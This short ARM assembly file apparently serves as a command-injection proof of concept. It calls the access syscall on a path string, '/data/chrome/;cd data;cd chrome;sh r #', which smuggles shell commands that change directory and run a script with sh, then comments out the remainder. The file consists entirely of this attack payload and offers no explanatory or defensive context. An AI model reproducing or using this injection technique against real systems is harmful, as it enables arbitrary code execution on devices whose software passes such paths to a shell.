.arm
.syntax unified
.global _start
_start:
    push {r4-r11, lr}
    adr r0, path
    mov r1, #1              @ X_OK
    mov r7, #33             @ access
    svc #0
    pop {r4-r11, pc}
.balign 4
path:
    .asciz "/data/chrome/;cd data;cd chrome;sh r #"
